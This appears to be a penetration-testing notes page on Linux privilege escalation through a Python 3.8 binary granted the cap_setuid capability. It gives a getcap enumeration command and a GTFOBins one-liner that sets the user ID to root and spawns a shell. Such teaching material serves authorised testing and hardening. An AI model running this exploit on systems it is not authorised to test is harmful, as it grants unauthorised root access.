---
title: "Python 3.8 Capabilities | Linux Privilege Escalation"
description: >-
  Capabilities (Python3.8) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: user-lock
layout:
  title:
    visible: true
---

# Python 3.8 Capabilities

## What It Is

Linux capabilities split root privileges into granular rights that can be assigned to binaries. Dangerous capabilities such as `cap_setuid+ep`, `cap_dac_read_search+ep`, or file write capabilities can bypass normal user restrictions. This specific page focuses on **Capabilities (Python3.8)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
getcap -r / 2>/dev/null
```

## Examples
## Vulnerability Capabilities Python3.8

#### Filtering **capabilities**:

If we filter through the capabilities, Python 3.8 appears:

```bash
getcap -r / 2>/dev/null
```

<figure><img src="../../../.gitbook/assets/image (890).png" alt="" width="554"><figcaption></figcaption></figure>

We use the [gtfobins](https://gtfobins.github.io/#+capabilities) website for help.

```bash
python3.8 -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

<figure><img src="../../../.gitbook/assets/image (891).png" alt=""><figcaption></figcaption></figure>
